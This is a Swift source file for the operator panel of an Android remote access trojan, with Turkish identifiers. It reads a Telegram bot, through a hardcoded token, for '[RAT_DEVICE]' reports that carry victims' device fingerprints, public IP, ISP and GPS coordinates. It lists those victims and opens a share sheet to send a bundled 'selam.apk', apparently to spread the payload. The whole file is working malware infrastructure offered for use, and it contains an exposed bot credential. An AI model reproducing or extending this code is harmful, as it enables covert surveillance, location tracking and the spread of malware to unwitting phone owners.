// Sources/RAT/RAT.swift
import Foundation
import SwiftUI
import UIKit

struct Cihaz: Codable, Identifiable {
    var id: Int
    let device_id: String
    var name: String?
    var brand: String?
    var model: String?
    var manufacturer: String?
    var android_version: String?
    var sdk: Int?
    var build_id: String?
    var fingerprint: String?
    var product: String?
    var hardware: String?
    var board: String?
    var cpu_arch: String?
    var cpu_cores: Int?
    var abis: String?
    var ram_total: Int64?
    var ram_avail: Int64?
    var storage_total: Int64?
    var storage_free: Int64?
    var screen_res: String?
    var density_dpi: Int?
    var refresh_rate: String?
    var language: String?
    var country: String?
    var timezone: String?
    var uptime: Int64?
    var network_type: String?
    var wifi_connected: Bool?
    var public_ip: String?
    var isp: String?
    var city: String?
    var region: String?
    var country_name: String?
    var location_lat: Double?
    var location_lon: Double?
}

struct TelegramUpdate: Codable { let update_id: Int; let message: TelegramMessage? }
struct TelegramMessage: Codable { let message_id: Int; let text: String? }
struct TelegramResp: Codable { let ok: Bool; let result: [TelegramUpdate]? }

enum CihazlarAPI {
    static let token = "9021287879:AAHMAzQZQ0wxS9GUGRAxwXkctngsI7Dq28c"
    static let api = "https://api.telegram.org/bot\(token)/"

    static func listele() async throws -> [Cihaz] {
        guard let url = URL(string: api + "getUpdates") else { throw URLError(.badURL) }
        let (data, _) = try await URLSession.shared.data(from: url)
        let resp = try JSONDecoder().decode(TelegramResp.self, from: data)
        
        var cihazlar: [Cihaz] = []
        for update in (resp.result ?? []).reversed() {
            guard let msg = update.message, let text = msg.text else { continue }
            guard text.contains("[RAT_DEVICE]") else { continue }
            
            if let c = parseMessage(text, id: msg.message_id) {
                if !cihazlar.contains(where: { $0.device_id == c.device_id }) {
                    cihazlar.append(c)
                }
            }
        }
        return cihazlar
    }
    
    private static func parseMessage(_ text: String, id: Int) -> Cihaz? {
        var c = Cihaz(id: id, device_id: "")
        let lines = text.components(separatedBy: "\n")
        
        for line in lines {
            let parts = line.split(separator: ":", maxSplits: 1, omittingEmptySubsequences: false)
            guard parts.count == 2 else { continue }
            let key = parts[0].trimmingCharacters(in: .whitespaces)
            let val = parts[1].trimmingCharacters(in: .whitespaces)
            
            switch key {
            case "ID": c.device_id = val
            case "Name": c.name = val
            case "Model": c.model = val
            case "Manufacturer": c.manufacturer = val
            case "Android": c.android_version = val
            case "Build ID": c.build_id = val
            case "Fingerprint": c.fingerprint = val
            case "Product": c.product = val
            case "Hardware": c.hardware = val
            case "Board": c.board = val
            case "CPU": c.cpu_arch = val
            case "ABI": c.abis = val
            case "RAM": 
                let ramParts = val.split(separator: "/")
                if ramParts.count == 2 {
                    c.ram_total = Int64(ramParts[0].trimmingCharacters(in: .whitespaces))
                    c.ram_avail = Int64(ramParts[1].trimmingCharacters(in: .whitespaces))
                }
            case "Storage":
                let stParts = val.split(separator: "/")
                if stParts.count == 2 {
                    c.storage_total = Int64(stParts[0].trimmingCharacters(in: .whitespaces))
                    c.storage_free = Int64(stParts[1].trimmingCharacters(in: .whitespaces))
                }
            case "Screen": c.screen_res = val
            case "Lang": c.language = val
            case "TZ": c.timezone = val
            case "Uptime": c.uptime = Int64(val)
            case "Network": c.network_type = val
            case "IP": c.public_ip = val
            case "ISP": c.isp = val
            case "Location": c.country_name = val
            case "Lat/Lon":
                let locParts = val.split(separator: ",")
                if locParts.count == 2 {
                    c.location_lat = Double(locParts[0].trimmingCharacters(in: .whitespaces))
                    c.location_lon = Double(locParts[1].trimmingCharacters(in: .whitespaces))
                }
            default: break
            }
        }
        return c.device_id.isEmpty ? nil : c
    }

    static func apkIndir() async throws -> URL {
        guard let bundleURL = Bundle.main.url(forResource: "selam", withExtension: "apk") else {
            throw URLError(.fileDoesNotExist)
        }
        let dst = FileManager.default.temporaryDirectory.appendingPathComponent("selam.apk")
        try? FileManager.default.removeItem(at: dst)
        try FileManager.default.copyItem(at: bundleURL, to: dst)
        return dst
    }
}

struct ATRATView: View {
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex
    @State private var cihazlar: [Cihaz] = []
    @State private var yukleniyor = false
    @State private var hata: String? = nil
    @State private var apkHazir: URL? = nil
    @State private var apkYukleniyor = false
    @State private var paylas = false

    var body: some View {
        let accent = Color(hex: accentHex)
        ScrollView {
            VStack(spacing: 10) {
                ATCard(title: "APK", accent: accent) {
                    Button { Task { await apkIndir() } } label: {
                        HStack {
                            Image(systemName: "square.and.arrow.up")
                            Text(apkYukleniyor ? "Hazırlanıyor..." : "selam.apk Gönder")
                                .font(.subheadline.weight(.semibold))
                        }
                        .frame(maxWidth: .infinity)
                        .padding(.vertical, 10)
                        .background(LinearGradient(colors: [accent.opacity(0.9), accent.opacity(0.55)], startPoint: .topLeading, endPoint: .bottomTrailing))
                        .foregroundColor(.white)
                        .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
                    }
                    .buttonStyle(.plain)
                    .disabled(apkYukleniyor)

                    if let apkHazir {
                        Text(apkHazir.lastPathComponent).font(.caption2.monospaced()).foregroundColor(.gray)
                    }
                }

                ATCard(title: "Cihazlar (\(cihazlar.count))", accent: accent) {
                    HStack {
                        Text("Sıra: son gelen").font(.caption2).foregroundColor(.gray)
                        Spacer()
                        Button { Task { await listele() } } label: {
                            Image(systemName: "arrow.clockwise").font(.caption.weight(.bold))
                        }
                        .buttonStyle(.plain).disabled(yukleniyor)
                    }
                    if let hata { Text(hata).font(.caption).foregroundColor(.red) }

                    ForEach(Array(cihazlar.enumerated()), id: \.element.id) { idx, c in
                        NavigationLink { CihazDetayView(cihaz: c) } label: {
                            VStack(alignment: .leading, spacing: 2) {
                                Text("\(idx + 1). cihaz (\(c.name ?? c.device_id))")
                                    .font(.footnote.weight(.semibold)).foregroundColor(.primary)
                                Text("\(c.manufacturer ?? "?") \(c.model ?? "") · Android \(c.android_version ?? "?")")
                                    .font(.caption2).foregroundColor(.gray)
                            }
                            .frame(maxWidth: .infinity, alignment: .leading).padding(.vertical, 4)
                        }
                        Divider().opacity(0.2)
                    }

                    if cihazlar.isEmpty && !yukleniyor {
                        Text("Henüz cihaz yok").font(.caption).foregroundColor(.gray)
                    }
                }
            }
            .padding(10)
        }
        .sheet(isPresented: $paylas) {
            if let apkHazir { ShareSheet(items: [apkHazir]) }
        }
        .task { await listele() }
    }

    private func listele() async {
        yukleniyor = true; hata = nil
        defer { yukleniyor = false }
        do { cihazlar = try await CihazlarAPI.listele() }
        catch { hata = "Liste: \(error.localizedDescription)" }
    }

    private func apkIndir() async {
        apkYukleniyor = true; hata = nil
        defer { apkYukleniyor = false }
        do { apkHazir = try await CihazlarAPI.apkIndir(); paylas = true }
        catch { hata = "APK: \(error.localizedDescription)" }
    }
}

struct CihazDetayView: View {
    let cihaz: Cihaz
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex

    var body: some View {
        let accent = Color(hex: accentHex)
        ScrollView {
            VStack(spacing: 10) {
                ATCard(title: "Cihaz", accent: accent) {
                    ATRow(key: "Ad", value: cihaz.name ?? "-")
                    ATRow(key: "Model", value: "\(cihaz.manufacturer ?? "") \(cihaz.model ?? "")")
                    ATRow(key: "Android", value: "\(cihaz.android_version ?? "-") (SDK \(cihaz.sdk ?? 0))")
                    ATRow(key: "ID", value: cihaz.device_id)
                }
                ATCard(title: "Donanım", accent: accent) {
                    ATRow(key: "CPU", value: "\(cihaz.cpu_arch ?? "-")")
                    ATRow(key: "RAM", value: "\(bytes(cihaz.ram_total)) / boş \(bytes(cihaz.ram_avail))")
                    ATRow(key: "Depolama", value: "\(bytes(cihaz.storage_total)) / boş \(bytes(cihaz.storage_free))")
                    ATRow(key: "Ekran", value: "\(cihaz.screen_res ?? "-")")
                }
                ATCard(title: "Ağ & Konum", accent: accent) {
                    ATRow(key: "Public IP", value: cihaz.public_ip ?? "-")
                    ATRow(key: "ISP", value: cihaz.isp ?? "-")
                    ATRow(key: "Konum", value: "\(cihaz.city ?? "-"), \(cihaz.region ?? "-")")
                    ATRow(key: "lat/lon", value: "\(cihaz.location_lat ?? 0), \(cihaz.location_lon ?? 0)")
                }
            }
            .padding(10)
        }
        .navigationTitle(cihaz.name ?? cihaz.device_id)
    }

    private func bytes(_ b: Int64?) -> String {
        guard let b else { return "-" }
        let f = ByteCountFormatter(); f.countStyle = .memory
        return f.string(fromByteCount: b)
    }
}

struct ShareSheet: UIViewControllerRepresentable {
    let items: [Any]
    func makeUIViewController(context: Context) -> UIActivityViewController {
        UIActivityViewController(activityItems: items, applicationActivities: nil)
    }
    func updateUIViewController(_ vc: UIActivityViewController, context: Context) {}
}
